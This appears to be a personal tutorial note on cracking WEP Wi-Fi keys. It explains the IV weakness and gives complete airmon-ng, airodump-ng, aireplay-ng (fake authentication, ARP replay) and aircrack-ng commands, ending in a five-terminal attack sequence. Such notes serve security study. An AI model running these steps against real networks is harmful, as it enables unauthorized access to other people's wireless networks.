# Network Hacking - Gaining Access - WEP Cracking

## Gaining Access Introduction

Gaining access to a network means cracking the password or bypassing the authentication. The method depends entirely on the encryption type:

| Encryption | Attack method |
|---|---|
| WEP | Statistical attack on IVs — fast and reliable |
| WPA/WPA2 | Capture handshake → wordlist or brute-force |
| WPA2 Enterprise | Requires different techniques (not covered here) |
| WPS enabled | WPS PIN attack (pixie dust, brute-force) |

WEP is ancient and broken. WPA2 is the current standard. Most modern networks use WPA2 or WPA3.

---

## Theory Behind Cracking WEP Encryption

### How WEP works

WEP (Wired Equivalent Privacy) encrypts data using the RC4 stream cipher. It uses a key combined with a random **Initialization Vector (IV)** to generate a keystream. The data is XORed with the keystream to produce ciphertext.

The IV is only 24 bits, which means there are only ~16 million possible values. On a busy network, IVs repeat constantly. When the same IV is used twice with the same key, the keystreams are identical — and XORing two ciphertexts with the same keystream reveals the plaintext.

### The attack

By collecting enough IVs (typically 50,000–200,000), statistical analysis can recover the key. The more data flying around, the faster I can crack it. If the network is quiet, I inject packets to generate more traffic.

> WEP was deprecated in 2004. If I see it on a real network, that network is ancient and badly maintained.

---

## WEP Cracking Basics

### The full process

1. Enable monitor mode
2. Run airodump-ng to capture packets from the target network
3. Inject packets if needed (to speed up IV collection)
4. Run aircrack-ng on the capture file once enough IVs are collected

```bash
# Step 1 — monitor mode
sudo airmon-ng start wlan0

# Step 2 — capture packets from target WEP network
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF \
                 --channel 6 \
                 --write wep-capture \
                 wlan0mon

# Step 4 — crack (run this in a separate terminal while capture is still running)
sudo aircrack-ng wep-capture-01.cap
```

Once aircrack-ng has enough IVs, it outputs the key — e.g. `KEY FOUND! [ AB:CD:EF:12:34 ]`.

---

## Fake Authentication Attack

The problem: to inject packets, my adapter needs to be "associated" with the AP — even though I'm not actually connected. The fake authentication attack does exactly this without knowing the WEP key.

```bash
sudo aireplay-ng --fakeauth 0 \
                 -a AA:BB:CC:DD:EE:FF \   # AP MAC
                 -h 00:11:22:33:44:55 \   # my adapter's MAC
                 wlan0mon
```

- `--fakeauth 0` — attempt once. Use a number like `30` to retry every 30 seconds.
- `-h` must match the MAC of my wireless interface (check with `ifconfig`)

A successful fake auth shows `Association successful :-)` in the output.

---

## ARP Request Replay Attack

Once associated, I inject ARP (Address Resolution Protocol) requests. The AP responds to each one with a new IV. This floods the capture file with unique IVs much faster than waiting for natural traffic.

```bash
sudo aireplay-ng --arpreplay \
                 -b AA:BB:CC:DD:EE:FF \   # AP MAC
                 -h 00:11:22:33:44:55 \   # my MAC
                 wlan0mon
```

This waits for a real ARP packet, captures it, then replays it repeatedly. The AP responds each time with a new encrypted ARP reply (new IV). The counter in the airodump-ng window goes up fast.

Once the `#Data` column in airodump-ng reaches ~50,000+, aircrack-ng can usually crack the key.

### Full WEP attack flow — all together

```bash
# Terminal 1 — monitor mode
sudo airmon-ng start wlan0

# Terminal 2 — capture
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF --channel 6 --write wep-crack wlan0mon

# Terminal 3 — fake auth
sudo aireplay-ng --fakeauth 0 -a AA:BB:CC:DD:EE:FF -h MY:MA:CA:DD:RE:SS wlan0mon

# Terminal 4 — ARP replay
sudo aireplay-ng --arpreplay -b AA:BB:CC:DD:EE:FF -h MY:MA:CA:DD:RE:SS wlan0mon

# Terminal 5 — crack (once #Data is high enough)
sudo aircrack-ng wep-crack-01.cap
```

---


_@kayShahbaaz (kayn0x)_
